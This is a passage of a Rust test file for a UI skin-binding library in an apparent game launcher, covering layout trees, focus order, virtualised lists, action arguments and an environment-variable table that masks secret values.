//! Binding (design 24 §2, design 27 §9 step 4, design 26 §8): the skin is the built-in Default
//! skin (`gogo_skins`) edited in memory (it always has [`GAME_PLAN_CARD`]), the data is the fixture scope.

use std::collections::BTreeMap;

use gogo_gui_testkit::{FixtureScope, GAME_ID};
use gogo_skin::expr::Scope;
use gogo_skin::ir::{DrawnBy, Fill, Kind, NodeId, Tree};
use gogo_skin::{
    ArgValue, BindErrorKind, Binding, Bound, Code, DefaultSkin, FallbackWhy, Input, Mode,
    PendingError, PopupContent, SkinPackage, UiState, Value,
};

type Files = Vec<(String, Vec<u8>)>;

/// A `game.update` plan card ahead of the game route's tabs. The shipped page has none,
/// and the rules about an app widget are tried on this one.
const GAME_PLAN_CARD: &str = r#"    plan-card for="game.update" args="{$id}" placement="inline" labels="verb" layout="stacked" markers="number" id="plan" {
        part "frame" style="plan-frame"
        part "title" style="plan-title"
        part "badge" style="plan-badge"
        part "step" style="plan-step"
        part "warning" style="plan-warning"
        part "confirm" style="plan-confirm"
        part "cancel" style="plan-cancel"
    }
    tabs "#;

fn base() -> Files {
    let mut f = gogo_skins::default().to_files();
    rep(&mut f, GAME, "    tabs ", GAME_PLAN_CARD);
    f
}

fn rep(f: &mut Files, path: &str, from: &str, to: &str) {
    let (_, data) = f
        .iter_mut()
        .find(|(p, _)| p == path)
        .unwrap_or_else(|| panic!("no file {path}"));
    let text = String::from_utf8(std::mem::take(data)).unwrap();
    assert!(text.contains(from), "`{from}` is not in {path}");
    *data = text.replacen(from, to, 1).into_bytes();
}

fn append(f: &mut Files, path: &str, extra: &str) {
    let (_, data) = f.iter_mut().find(|(p, _)| p == path).unwrap();
    data.extend(extra.as_bytes());
}

fn rm(f: &mut Files, path: &str) {
    let n = f.len();
    f.retain(|(p, _)| p != path);
    assert!(f.len() < n, "no file {path}");
}

const GAME: &str = "routes/game.kdl";

/// A node added to the game route, ahead of its tabs.
fn game_insert(f: &mut Files, node: &str) {
    rep(f, GAME, "    tabs ", &format!("    {node}\n    tabs "));
}

/// A skin that loads with every route.
fn skin(name: &str, f: Files) -> SkinPackage {
    let pkg = skin_loose(name, f);
    assert!(
        pkg.report().findings().iter().all(|f| !f.is_error()),
        "{}",
        pkg.report()
    );
    pkg
}

/// A skin that may have lost routes at load.
fn skin_loose(name: &str, mut f: Files) -> SkinPackage {
    if name != "default" {
        rep(
            &mut f,
            "skin.kdl",
            "skin \"default\"",
            &format!("skin \"{name}\""),
        );
    }
    match SkinPackage::from_files(name, f) {
        Ok(p) => p,
        Err(r) => panic!("{r}"),
    }
}

fn default_skin() -> SkinPackage {
    skin("default", base())
}

fn bind_in(
    pkg: &SkinPackage,
    route: &str,
    scope: &FixtureScope,
    ui: &UiState,
) -> Result<Bound, gogo_skin::BindError> {
    pkg.bind(
        route,
        &Binding {
            scope,
            ui,
            mode: Mode::Dark,
            default: None,
        },
    )
}

fn bind(pkg: &SkinPackage, route: &str, scope: &FixtureScope) -> Bound {
    let ui = UiState::defaults(&pkg.manifest);
    match bind_in(pkg, route, scope, &ui) {
        Ok(b) => b,
        Err(e) => panic!("{e}"),
    }
}

fn keys(t: &Tree) -> Vec<String> {
    t.iter()
        .map(|id| t.key(id).unwrap_or_default().to_owned())
        .collect()
}

/// The text of every text node, in document order.
fn texts(t: &Tree) -> Vec<String> {
    t.iter()
        .filter_map(|id| match &t.get(id)?.kind {
            Kind::Text { text, .. } => Some(text.clone()),
            _ => None,
        })
        .collect()
}

fn call(scope: &FixtureScope, name: &str) -> Value {
    scope.call(name, &[&Value::str(GAME_ID)]).unwrap().unwrap()
}

fn builds(n: usize) -> Value {
    Value::List(
        (0..n)
            .map(|i| {
                let mut m = BTreeMap::new();
                m.insert("version".to_owned(), Value::str(format!("v{i}")));
                m.insert("date".to_owned(), Value::Num(1.0e9));
                m.insert("size".to_owned(), Value::Num(1.0e9));
                m.insert("generation".to_owned(), Value::Num(2.0));
                m.insert("legacy".to_owned(), Value::Bool(false));
                m.insert("newest".to_owned(), Value::Bool(false));
                m.insert("this_machine".to_owned(), Value::Bool(false));
                Value::Map(m)
            })
            .collect(),
    )
}

// ---- the tree ----

#[test]
fn keys_are_unique_and_the_same_for_the_same_skin_and_other_data() {
    let pkg = default_skin();
    let a = bind(&pkg, "shell", &FixtureScope::new());
    let mut scope = FixtureScope::new();
    let Value::Map(mut g) = call(&scope, "game") else {
        panic!("not a record")
    };
    g.insert("title".to_owned(), Value::str("Another Title"));
    scope.set_call("game", GAME_ID, Value::Map(g));
    let b = bind(&pkg, "shell", &scope);
    assert_eq!(keys(&a.tree), keys(&b.tree));
    let mut seen = std::collections::BTreeSet::new();
    assert!(keys(&a.tree).into_iter().all(|k| seen.insert(k)));
    // The data did change what is drawn.
    assert_ne!(texts(&a.tree), texts(&b.tree));
    assert!(texts(&b.tree).contains(&"Another Title".to_owned()));
    // `each` and a component are in the keys.
    assert!(keys(&a.tree).iter().any(|k| k.contains("/each.")));
    assert!(keys(&a.tree).iter().any(|k| k.contains("/use.")));
}

#[test]
fn the_focus_order_is_the_document_order_of_the_actions() {
    // S13: every node with an action is focusable, in document order.
    let pkg = default_skin();
    let b = bind(&pkg, "shell", &FixtureScope::new());
    let actions = b.tree.action_nodes();
    assert!(actions.len() > 10);
    // Every action is in the focus order, in document order; a menu button is focusable
    // without an action of its own.
    let focus: Vec<NodeId> = b
        .tree
        .focus_order()
        .into_iter()
        .filter(|id| b.tree.get(*id).is_some_and(|n| n.action.is_some()))
        .collect();
    assert_eq!(actions, focus);
    for id in actions {
        let n = b.tree.get(id).unwrap();
        assert!(n.a11y.focusable);
        // S14: and each has a name.
        assert!(n.a11y.name.as_deref().is_some_and(|s| !s.trim().is_empty()));
        let r = n.action.unwrap();
        assert!(b.actions.get(r).is_some());
    }
}

#[test]
fn styles_states_and_tokens_reach_the_nodes() {
    let mut f = base();
    game_insert(&mut f, "chip \"Warned\" tone=\"paused\"");
    let pkg = skin("default", f);
    let b = bind(&pkg, "game", &FixtureScope::new());
    let t = &b.tree;
    // The page style, then the primary style over the button style, with the token's
    // value in the active mode.
    let page = t.get(t.root()).unwrap();
    assert!(matches!(&page.paint.fill, Some(Fill::Solid(c)) if c.0[3] == 255));
    let play = t.get(t.by_name("play").unwrap()).unwrap();
    assert!(matches!(&play.paint.fill, Some(Fill::Solid(c)) if c.0 == [59, 98, 196, 255]));
    // `:focus` is the focus paint, and only where the style has one.
    assert!(play.focus_paint.is_some());
    // `upper` is applied to the text a card title, a label and a text element show.
    assert!(texts(t).contains(&"BUILDS".to_owned()), "{:?}", texts(t));
    assert!(texts(t).contains(&"RUNS WITH".to_owned()));
    // The tone picks the `chip.paused` style variant, which sets the colour.
    let warn = t
        .iter()
        .find_map(|id| match &t.get(id)?.kind {
            Kind::Text { text, style } if text == "Warned" => Some(style.clone()),
            _ => None,
        })
        .unwrap();
    assert_eq!(warn.color.0, [232, 185, 90, 255]);
}

#[test]
fn an_unknown_mode_is_an_error() {
    // The Default skin with its dark set only.
    let default = gogo_skins::default();
    let files = default.to_files().into_iter().map(|(path, data)| {
        let text = String::from_utf8_lossy(&data).into_owned();
        let text = match path.as_str() {
            "skin.kdl" => text.replace("modes \"dark\" \"light\"", "modes \"dark\""),
            "tokens.kdl" => text[..text.find("tokens \"light\"").expect("a light set")].into(),
            _ => return (path, data),
        };
        (path, text.into_bytes())
    });
    let pkg = SkinPackage::from_files(default.name, files).unwrap_or_else(|r| panic!("{r}"));
    let scope = FixtureScope::new();
    let ui = UiState::defaults(&pkg.manifest);
    let err = pkg
        .bind(
            "game",
            &Binding {
                scope: &scope,
                ui: &ui,
                mode: Mode::Light,
                default: None,
            },
        )
        .unwrap_err();
    assert!(matches!(err.kind(), BindErrorKind::NoMode(Mode::Light)));
}

// ---- control flow ----

#[test]
fn when_each_and_switch() {
    let mut f = base();
    game_insert(
        &mut f,
        "text \"shown\" when=\"{g.title == 'Example Quest'}\" id=\"w-yes\"\n    text \"hidden\" when=\"{g.runs_via == linux}\" id=\"w-no\"\n    each \"b\" in=\"{game.builds($id) | take 3}\" { text \"{b.version}\" id=\"item\" }\n    switch \"{ui.view}\" { case \"grid\" { text \"grid\" id=\"sw-grid\" }\n    case \"list\" { text \"list\" id=\"sw-list\" }\n    else { text \"else\" id=\"sw-else\" } }",
    );
    let pkg = skin("default", f);
    let scope = FixtureScope::new();
    let mut ui = UiState::defaults(&pkg.manifest);
    let b = bind_in(&pkg, "game", &scope, &ui).unwrap();
    assert!(b.tree.by_name("w-yes").is_some());
    assert!(b.tree.by_name("w-no").is_none());
    let items: Vec<String> = b
        .tree
        .iter()
        .filter(|&id| b.tree.get(id).unwrap().name.as_deref() == Some("item"))
        .map(|id| b.tree.key(id).unwrap().to_owned())
        .collect();
    assert_eq!(items.len(), 3);
    assert!(items[2].contains("#2"), "{items:?}");
    assert!(b.tree.by_name("sw-grid").is_some());
    assert!(b.tree.by_name("sw-list").is_none());

    ui.set(&pkg.manifest, "view", Value::str("list")).unwrap();
    let b = bind_in(&pkg, "game", &scope, &ui).unwrap();
    assert!(b.tree.by_name("sw-grid").is_none());
    assert!(b.tree.by_name("sw-list").is_some());
}

#[test]
fn a_switch_without_a_match_or_an_else_draws_nothing() {
    let mut f = base();
    game_insert(
        &mut f,
        "switch \"{ui.view}\" { case \"nothing\" { text \"x\" id=\"sw-x\" } }",
    );
    let pkg = skin("default", f);
    let b = bind(&pkg, "game", &FixtureScope::new());
    assert!(b.tree.by_name("sw-x").is_none());
}

#[test]
fn a_scroll_element_makes_a_scroll_container() {
    let mut f = base();
    game_insert(
        &mut f,
        "scroll id=\"long\" label=\"Notes\" { text \"one\" }",
    );
    rep(
        &mut f,
        "styles.kdl",
        "style \"scrollbar\" { w 8 }",
        "style \"scrollbar\" { w 12; fill \"#101010\" }",
    );
    rep(
        &mut f,
        "styles.kdl",
        "fill @outline; radius 4 }",
        "fill \"#202020\"; radius 3 }",
    );
    let pkg = skin("default", f);
    let b = bind(&pkg, "game", &FixtureScope::new());
    let node = b
        .tree
        .iter()
        .filter_map(|id| b.tree.get(id))
        .find(|n| n.name.as_deref() == Some("long"))
        .expect("the scroll node");
    let spec = node.scroll.as_ref().expect("a spec");
    assert_eq!((spec.width, spec.radius), (12.0, 3.0));
    assert_eq!(
        spec.track,
        Some(Fill::Solid(gogo_skin::ir::Color([16, 16, 16, 255])))
    );
    assert_eq!(
        spec.thumb,
        Fill::Solid(gogo_skin::ir::Color([32, 32, 32, 255]))
    );
    assert_eq!(node.a11y.name.as_deref(), Some("Notes"));
    // Inside the outlet, or holding it: its own offset per route. This one is bound
    // with no shell around it.
    let containers: Vec<_> = b
        .tree
        .iter()
        .filter_map(|id| b.tree.get(id)?.scroll.as_ref().map(|s| s.per_route))
        .collect();
    assert_eq!(containers, [false]);
    let shell = bind(&pkg, "shell", &FixtureScope::new());
    let containers: Vec<_> = shell
        .tree
        .iter()
        .filter_map(|id| {
            let node = shell.tree.get(id)?;
            Some((node.name.clone()?, node.scroll.as_ref()?.per_route))
        })
        .collect();
    let containers: Vec<_> = containers.iter().map(|(n, p)| (&**n, *p)).collect();
    assert_eq!(containers, [("nav", false), ("main", true), ("long", true)]);
    b.tree.validate().expect("a valid tree");
}

/// The game route with `node` in a scroll container, bound with `lists`.
fn windowed(node: &str, n: usize, lists: &gogo_skin::Lists) -> Bound {
    let mut f = base();
    game_insert(&mut f, &format!("scroll {{\n{node}\n}}"));
    let pkg = skin("default", f);
    let mut scope = FixtureScope::new();
    scope.set_call("game.builds", GAME_ID, builds(n));
    let ui = UiState::defaults(&pkg.manifest);
    pkg.bind_windowed(
        "game",
        &Binding {
            scope: &scope,
            ui: &ui,
            mode: Mode::Dark,
            default: None,
        },
        lists,
    )
    .unwrap_or_else(|e| panic!("{e}"))
}

/// The indices of the bound items of the list whose key holds `of`.
fn items_of(t: &Tree, of: &str) -> Vec<u32> {
    t.iter()
        .filter(|&id| t.key(id).is_some_and(|k| k.contains(of)))
        .filter_map(|id| t.get(id)?.item)
        .collect()
}

const LIST: &str = "list \"b\" in=\"{game.builds($id)}\" columns=2 item-h=50 gap=10 label=\"All\" {\n\
     button \"Get {b.version}\" action=\"library.refresh\" id=\"get\"\n}";

#[test]
fn a_list_binds_the_rows_in_view_the_ends_and_those_by_the_focus() {
    let lists = gogo_skin::Lists {
        height: 100.0,
        ..gogo_skin::Lists::default()
    };
    let b = windowed(LIST, 5_000, &lists);
    let list = b
        .tree
        .iter()
        .find(|&id| b.tree.get(id).is_some_and(|n| n.list.is_some()))
        .expect("the list");
    let key = b.tree.key(list).expect("a key").to_owned();
    let meta = b.tree.get(list).and_then(|n| n.list.clone()).expect("meta");
    assert_eq!((meta.count, meta.columns, meta.gap), (5_000, 2, 10.0));
    // Rows 0 and 1 seen, three more, and the last row.
    assert_eq!(meta.window, 0..5);
    let mut want: Vec<u32> = (0..10).collect();
    want.extend([4_998, 4_999]);
    assert_eq!(items_of(&b.tree, &key), want);

    // Elsewhere, with the focus on an item far away.
    let there = gogo_skin::Lists {
        height: 100.0,
        shown: [(key.clone(), 100..102)].into(),
        focus: Some(format!("{key}/i#1001/button.0")),
        ..gogo_skin::Lists::default()
    };
    let b = windowed(LIST, 5_000, &there);
    let mut want = vec![0, 1];
    want.extend(194..210);
    // Row 500 holds item 1001: it and its neighbours.
    want.extend(998..1_004);
    want.extend([4_998, 4_999]);
    want.sort_unstable();
    assert_eq!(items_of(&b.tree, &key), want);
    // Keys are by the item's place in the whole list.
    assert!(b.tree.by_key(&format!("{key}/i#194/button.0")).is_some());
    b.tree.validate().expect("a valid tree");
}

const FITTED: &str = "list \"b\" in=\"{game.builds($id)}\" columns=4 item-w=100 item-h=50 gap=10 label=\"All\" {\n\
     button \"Get {b.version}\" action=\"library.refresh\" id=\"get\"\n}";

/// The list's fit and the items in its first row, bound with its width at `width`
/// (`None`: not laid out yet).
fn fitted(width: Option<f32>) -> (gogo_skin::ir::ColumnFit, usize) {
    let first = windowed(FITTED, 40, &gogo_skin::Lists::default());
    let list = first
        .tree
        .iter()
        .find(|&id| first.tree.get(id).is_some_and(|n| n.fit.is_some()))
        .expect("the list");
    let key = first.tree.key(list).expect("a key").to_owned();
    let lists = gogo_skin::Lists {
        height: 100.0,
        widths: width.map(|w| (key.clone(), w)).into_iter().collect(),
        ..gogo_skin::Lists::default()
    };
    let b = windowed(FITTED, 40, &lists);
    b.tree.validate().expect("a valid tree");
    let list = b.tree.by_key(&key).expect("the list");
    let row = b.tree.children(list)[0];
    let fit = b.tree.get(list).and_then(|n| n.fit).expect("a fit");
    if let Some(meta) = b.tree.get(list).and_then(|n| n.list.clone()) {
        assert_eq!(meta.columns, fit.columns);
    }
    (fit, b.tree.children(row).len())
}

#[test]
fn a_list_with_an_item_width_puts_as_many_side_by_side_as_fit() {
    // Not laid out yet: its most.
    assert_eq!(fitted(None).0.columns, 4);
    // Two items of 100 and a gap of 10 need 210 px.
    for (width, want) in [
        (90.0, 1),
        (209.9, 1),
        (210.0, 2),
        (319.0, 2),
        (320.0, 3),
        (2_000.0, 4),
    ] {
        let (fit, items) = fitted(Some(width));
        assert_eq!((fit.columns, items), (want, want as usize), "{width}");
        assert_eq!((fit.item_w, fit.most, fit.gap), (100.0, 4, 10.0));
        // The count it was bound with is the one the same width asks for again.
        assert_eq!(fit.columns_for(width), fit.columns, "{width}");
    }
}

#[test]
fn an_item_width_out_of_range_is_refused() {
    for bad in ["0", "10001", "\"wide\""] {
        let mut f = base();
        game_insert(
            &mut f,
            &format!(
                "list \"b\" in=\"{{game.builds($id)}}\" item-w={bad} item-h=50 {{ text \"{{b.version}}\" }}"
            ),
        );
        let pkg = skin("default", f);
        let scope = FixtureScope::new();
        let ui = UiState::defaults(&pkg.manifest);
        let err = pkg
            .bind(
                "game",
                &Binding {
                    scope: &scope,
                    ui: &ui,
                    mode: Mode::Dark,
                    default: None,
                },
            )
            .expect_err(bad);
        assert!(format!("{err:?}").contains("item-w"), "{bad}: {err:?}");
    }
}

#[test]
fn a_table_with_rows_of_one_height_is_virtualised_in_a_scroll_container() {
    let table =
        "data-table label=\"All\" rows=\"{game.builds($id)}\" { col \"V\" \"{row.version}\" }";
    let lists = gogo_skin::Lists {
        height: 88.0,
        ..gogo_skin::Lists::default()
    };
    let b = windowed(table, 3_000, &lists);
    let body = b
        .tree
        .iter()
        .find(|&id| b.tree.get(id).is_some_and(|n| n.list.is_some()))
        .expect("the body");
    let key = b.tree.key(body).expect("a key").to_owned();
    assert!(key.ends_with("/body"), "{key}");
    let rows = items_of(&b.tree, key.trim_end_matches("/body"));
    assert_eq!(rows, [0, 1, 2, 3, 4, 2_999]);
    assert!(b.tree.len() < 400, "{}", b.tree.len());
}

#[test]
fn outside_a_scroll_container_a_list_is_whole_up_to_the_cap() {
    let mut f = base();
    game_insert(&mut f, LIST);
    let pkg = skin("default", f);
    let mut scope = FixtureScope::new();
    scope.set_call("game.builds", GAME_ID, builds(1_500));
    let ui = UiState::defaults(&pkg.manifest);
    let b = pkg
        .bind_windowed(
            "game",
            &Binding {
                scope: &scope,
                ui: &ui,
                mode: Mode::Dark,
                default: None,
            },
            &gogo_skin::Lists::default(),
        )
        .unwrap_or_else(|e| panic!("{e}"));
    assert!(
        b.tree
            .iter()
            .all(|id| b.tree.get(id).is_some_and(|n| n.list.is_none()))
    );
    let buttons = keys(&b.tree)
        .iter()
        .filter(|k| k.contains("/i#") && k.ends_with("button.0"))
        .count();
    assert_eq!(buttons, 1_000);
}

#[test]
fn a_list_is_cut_at_a_thousand_silently() {
    let mut f = base();
    game_insert(
        &mut f,
        "each \"b\" in=\"{game.builds($id)}\" { text \"{b.version}\" id=\"item\" }",
    );
    rep(
        &mut f,
        GAME,
        "rows=\"{game.builds($id) | take 4}\"",
        "rows=\"{game.builds($id)}\"",
    );
    let pkg = skin("default", f);
    let mut scope = FixtureScope::new();
    scope.set_call("game.builds", GAME_ID, builds(1500));
    let b = bind(&pkg, "game", &scope);
    let count = |name: &str| {
        b.tree
            .iter()
            .filter(|&id| b.tree.get(id).unwrap().name.as_deref() == Some(name))
            .count()
    };
    assert_eq!(count("item"), 1000);
    // One row node for each of a thousand rows in the table.
    let rows = keys(&b.tree)
        .iter()
        .filter(|k| k.rsplit('/').next().is_some_and(|l| l.starts_with("row#")))
        .count();
    assert_eq!(rows, 1000);
}

#[test]
fn a_route_that_binds_to_too_many_nodes_fails() {
    // Two repeats of a thousand: data can't make a valid skin fail to load, but it can
    // make a route too big to bind.
    let mut f = base();
    game_insert(
        &mut f,
        "each \"a\" in=\"{game.builds($id)}\" { each \"b\" in=\"{game.builds($id)}\" { text \"{b.version}\" } }",
    );
    let pkg = skin("default", f);
    let mut scope = FixtureScope::new();
    scope.set_call("game.builds", GAME_ID, builds(1500));
    let ui = UiState::defaults(&pkg.manifest);
    let err = bind_in(&pkg, "game", &scope, &ui).unwrap_err();
    assert!(
        matches!(err.kind(), BindErrorKind::TooManyNodes(_)),
        "{err}"
    );
}

#[test]
fn each_over_a_value_that_is_not_a_list_fails_and_null_is_empty() {
    // The loader can't tell what `first` gives; the data decides.
    let mut f = base();
    game_insert(&mut f, "each \"b\" in=\"{$id}\" { text \"x\" id=\"item\" }");
    let pkg = skin("default", f);
    let mut scope = FixtureScope::new();
    let ui = UiState::defaults(&pkg.manifest);
    let err = bind_in(&pkg, "game", &scope, &ui).unwrap_err();
    assert!(
        matches!(err.kind(), BindErrorKind::NotAList { .. }),
        "{err}"
    );

    let mut f = base();
    game_insert(
        &mut f,
        "each \"b\" in=\"{g.runs_via | first}\" { text \"x\" id=\"item\" }",
    );
    let pkg = skin("default", f);
    // Text is not a list, so `first` fails; null passes through, and null is empty.
    assert!(bind_in(&pkg, "game", &scope, &ui).is_err());
    let Value::Map(mut g) = call(&scope, "game") else {
        panic!("not a record")
    };
    g.insert("runs_via".to_owned(), Value::Null);
    scope.set_call("game", GAME_ID, Value::Map(g));
    let b = bind_in(&pkg, "game", &scope, &ui).unwrap();
    assert!(b.tree.by_name("item").is_none());
}

// ---- actions ----

#[test]
fn actions_are_prepared_with_their_arguments() {
    let pkg = default_skin();
    let b = bind(&pkg, "game", &FixtureScope::new());
    let find = |name: &str| {
        b.actions
            .iter()
            .filter(move |(_, c)| c.spec.name == name)
            .map(|(_, c)| c)
            .collect::<Vec<_>>()
    };
    // The stock tile forwards `dlc.add` with `{$id} all`: both terms arrive.
    let add = find("dlc.add");
    assert_eq!(add.len(), 1);
    let vals: Vec<(&str, String)> = add[0]
        .args
        .iter()
        .map(|a| match &a.value {
            ArgValue::Value(v) => (a.param.name, v.display()),
            ArgValue::OnInput(_) => panic!("known now"),
        })
        .collect();
    assert_eq!(vals, [("id", "1".to_owned()), ("dlc", "all".to_owned())]);
    assert!(add[0].location.starts_with("components/") || add[0].location.starts_with("routes/"));

    // `nav.go game {$id} files`: the route, then its parameters by name.
    let nav = find("nav.go");
    let files = nav
        .iter()
        .find(|c| {
            c.args
                .iter()
                .any(|a| a.route_param.is_some_and(|p| p.name == "section"))
        })
        .expect("the files button");
    let shown: Vec<(Option<&str>, String)> = files
        .args
        .iter()
        .map(|a| match &a.value {
            ArgValue::Value(v) => (a.route_param.map(|p| p.name), v.display()),
            ArgValue::OnInput(_) => panic!("known now"),
        })
        .collect();
    assert_eq!(
        shown,
        [
            (None, "game".to_owned()),
            (Some("id"), "1".to_owned()),
            (Some("section"), "files".to_owned())
        ]
    );
}

#[test]
fn an_argument_that_reads_the_input_waits_for_it() {
    let pkg = default_skin();
    let scope = FixtureScope::new();
    let b = bind(&pkg, "game", &scope);
    let call = |name: &str| {
        b.actions
            .iter()
            .find(|(_, c)| c.spec.name == name)
            .map(|(_, c)| c)
            .unwrap_or_else(|| panic!("no {name}"))
    };
    // A toggle: `{not on}` is the state after the input.
    let toggle = call("snapshot.set_auto");
    let ArgValue::OnInput(p) = &toggle.args[1].value else {
        panic!("waits for the input")
    };
    let input = |on| Input {
        on: Some(on),
        value: None,
    };
    assert_eq!(p.eval(&scope, &input(true)).unwrap(), Value::Bool(false));
    assert_eq!(p.eval(&scope, &input(false)).unwrap(), Value::Bool(true));
    assert!(matches!(&toggle.args[0].value, ArgValue::Value(v) if v.display() == "1"));
    // A select: `{value}` is the option chosen.
    let select = call("runner.set_renderer");
    let ArgValue::OnInput(p) = &select.args[1].value else {
        panic!("waits for the input")
    };
    let chosen = Input {
        on: None,
        value: Some(Value::str("wined3d")),
    };
    assert_eq!(p.eval(&scope, &chosen).unwrap(), Value::str("wined3d"));
}

#[test]
fn a_masked_value_never_becomes_an_argument() {
    // S1, S2: the action would get a secret.
    let mut f = base();
    game_insert(
        &mut f,
        "each \"e\" in=\"{game.env($id)}\" { button \"Copy\" action=\"game.open_folder\" args=\"{$id} {true ? e.value : 'game'}\" }",
    );
    let pkg = skin("default", f);
    let mut scope = FixtureScope::new();
    let mut row = BTreeMap::new();
    row.insert("name".to_owned(), Value::str("TOKEN"));
    row.insert("value".to_owned(), Value::Masked);
    scope.set_call("game.env", GAME_ID, Value::List(vec![Value::Map(row)]));
    let ui = UiState::defaults(&pkg.manifest);
    let err = bind_in(&pkg, "game", &scope, &ui).unwrap_err();
    assert!(matches!(err.kind(), BindErrorKind::Masked(_)), "{err}");

    // Shown as text, it reads as the mask and nothing else.
    let mut f = base();
    game_insert(
        &mut f,
        "each \"e\" in=\"{game.env($id)}\" { text \"{e.name}: {e.value}\" id=\"env\" }",
    );
    let pkg = skin("default", f);
    let b = bind_in(&pkg, "game", &scope, &ui).unwrap();
    let id = b.tree.by_name("env").unwrap();
    let Kind::Text { text, .. } = &b.tree.get(id).unwrap().kind else {
        panic!("not text")
    };
    assert_eq!(
        text,
        &format!("TOKEN: {}", Value::Masked.display()),
        "the masked value is its mask"
    );
}

#[test]
fn a_control_whose_name_comes_out_empty_fails_the_route() {
    // S14: the loader accepts a text that is a template; the data decides.
    let mut f = base();
    game_insert(
        &mut f,
        "button \"{g.runs_via}\" action=\"game.verify\" args=\"{$id}\"",
    );
    let pkg = skin("default", f);
    let mut scope = FixtureScope::new();
    let ui = UiState::defaults(&pkg.manifest);
    assert!(bind_in(&pkg, "game", &scope, &ui).is_ok());
    let Value::Map(mut g) = call(&scope, "game") else {
        panic!("not a record")
    };
    g.insert("runs_via".to_owned(), Value::Null);
    scope.set_call("game", GAME_ID, Value::Map(g));
    let err = bind_in(&pkg, "game", &scope, &ui).unwrap_err();
    assert!(matches!(err.kind(), BindErrorKind::NoName(_)), "{err}");
}

#[test]
fn a_menu_with_a_blank_label_is_named_by_its_text_or_fails_the_route() {
    // S14, as for a button: a template that comes out blank is no name.
    let mut f = base();
    game_insert(
        &mut f,
        "menu \"{g.runs_via}\" label=\"{g.runs_via}\" id=\"extra\" {\n        item \"A\"\n    }",
    );
    game_insert(
        &mut f,
        "menu \"Shown\" label=\" \" id=\"blank\" {\n        item \"A\"\n    }",
    );
    let pkg = skin("default", f);
    let mut scope = FixtureScope::new();
    let ui = UiState::defaults(&pkg.manifest);
    let bound = bind_in(&pkg, "game", &scope, &ui).unwrap();
    let blank = bound.tree.by_name("blank").unwrap();
    assert_eq!(
        bound.tree.get(blank).unwrap().a11y.name.as_deref(),
        Some("Shown")
    );

    let Value::Map(mut g) = call(&scope, "game") else {
        panic!("not a record")
    };
    g.insert("runs_via".to_owned(), Value::Null);
    scope.set_call("game", GAME_ID, Value::Map(g));
    let err = bind_in(&pkg, "game", &scope, &ui).unwrap_err();
    assert!(matches!(err.kind(), BindErrorKind::NoName(_)), "{err}");
}

#[test]
fn a_menus_focus_paint_is_its_styles_focus_state_like_a_buttons() {
    let mut f = base();
    append(
        &mut f,
        "styles.kdl",
        "style \"ringed\" {\n    :on { fill \"#112233\" }\n    :focus { ring 3 \"#ff0000\" }\n}\n",
    );
    for (id, extra) in [
        ("ringed", "style=\"ringed\""),
        ("current", "style=\"ringed\" on=#true"),
        ("plain", ""),
    ] {
        game_insert(
            &mut f,
            &format!("menu \"Shown\" {extra} id=\"{id}\" {{\n        item \"A\"\n    }}"),
        );
    }
    let b = bind(&skin("default", f), "game", &FixtureScope::new());
    let node = |id: &str| b.tree.get(b.tree.by_name(id).unwrap()).unwrap();
    for id in ["ringed", "current"] {
        let focus = node(id).focus_paint.as_ref().expect("a focus paint");
        assert_eq!(focus.ring.expect("a ring").width, 3.0, "{id}");
        // Over the state the menu is in.
        assert_eq!(focus.fill, node(id).paint.fill, "{id}");
    }
    assert!(node("plain").focus_paint.is_none());
}

// ---- app widgets ----

/// The texts under the `env-table` slot.
fn table_texts(b: &Bound) -> Vec<String> {
    let table = b
        .widgets
        .iter()
        .find(|w| w.widget.name == "env-table")
        .expect("an env-table");
    b.tree
        .iter()
        .filter_map(|id| {
            let node = b.tree.get(id)?;
            let DrawnBy::App(part) = node.drawn_by else {
                return None;
            };
            match &node.kind {
                Kind::Text { text, .. } if part.widget == table.id => Some(text.clone()),
                _ => None,
            }
        })
        .collect()
}

#[test]
fn the_env_table_draws_a_row_a_variable_with_secrets_masked() {
    let b = bind(&default_skin(), "game", &FixtureScope::new());
    assert_eq!(
        table_texts(&b),
        [
            // The skin's own `part "title" style="card-title"` is capitals.
            "ENVIRONMENT",
            "Add",
            "DXVK_HUD",
            "Override · replaces Default",
            "fps",
            "…",
            "EXAMPLE_API_TOKEN",
            "Override",
            "••••••",
            "Reveal",
            "…",
            "PROTON_ENABLE_WAYLAND",
            "Renderer",
            "1",
            "…",
            "WINEDLLOVERRIDES",
            "Launcher",
            "d3d11=n,b",
        ]
    );
    let mask = b
        .tree
        .iter()
        .filter_map(|id| b.tree.get(id))
        .find(|n| matches!(&n.kind, Kind::Text { text, .. } if text == "••••••"))
        .expect("the mask");
    assert_eq!(mask.a11y.name.as_deref(), Some("hidden value"));
}

/// The call behind an [`ActionRef`], as `name arg…`.
fn spelled(b: &Bound, action: gogo_skin::ir::ActionRef) -> String {
    let call = b.actions.get(action).expect("in the table");
    let mut words = vec![call.spec.name.to_owned()];
    for arg in &call.args {
        match &arg.value {
            ArgValue::Value(v) => words.push(v.display()),
            other => panic!("{other:?}"),
        }
    }
    words.join(" ")
}

/// The controls of the table by accessible name, with what each one calls.
fn table_controls(b: &Bound) -> Vec<(String, Option<String>)> {
    b.tree
        .iter()
        .filter_map(|id| {
            let node = b.tree.get(id)?;
            let DrawnBy::App(_) = node.drawn_by else {
                return None;
            };
            node.a11y.focusable.then(|| {
                (
                    node.a11y.name.clone().unwrap_or_default(),
                    node.action.map(|a| spelled(b, a)),
                )
            })
        })
        .collect()
}

#[test]
fn a_rows_menu_holds_edit_and_unset_where_they_apply() {
    let b = bind(&default_skin(), "game", &FixtureScope::new());
    let add = format!("env.edit {GAME_ID}");
    assert_eq!(
        table_controls(&b),
        [
            ("Add a variable".to_owned(), Some(add)),
            ("Actions for DXVK_HUD".to_owned(), None),
            // A secret can be revealed: the app's own control, not an action.
            ("Reveal EXAMPLE_API_TOKEN".to_owned(), None),
            ("Actions for EXAMPLE_API_TOKEN".to_owned(), None),
            ("Actions for PROTON_ENABLE_WAYLAND".to_owned(), None),
            // WINEDLLOVERRIDES is gogo's own: it has no menu.
        ]
    );
    let menus: Vec<Vec<String>> = b
        .popups
        .iter()
        .filter(|p| {
            matches!(
                b.tree.get(p.node).map(|n| n.drawn_by),
                Some(DrawnBy::App(_))
            )
        })
        .map(|p| {
            let PopupContent::Menu(items) = &p.content else {
                panic!("a menu");
            };
            items
                .iter()
                .map(|i| spelled(&b, i.action.expect("an action")))
                .collect()
        })
        .collect();
    assert_eq!(
        menus,
        [
            vec![
                format!("env.edit {GAME_ID} DXVK_HUD"),
                format!("env.unset {GAME_ID} DXVK_HUD"),
            ],
            vec![
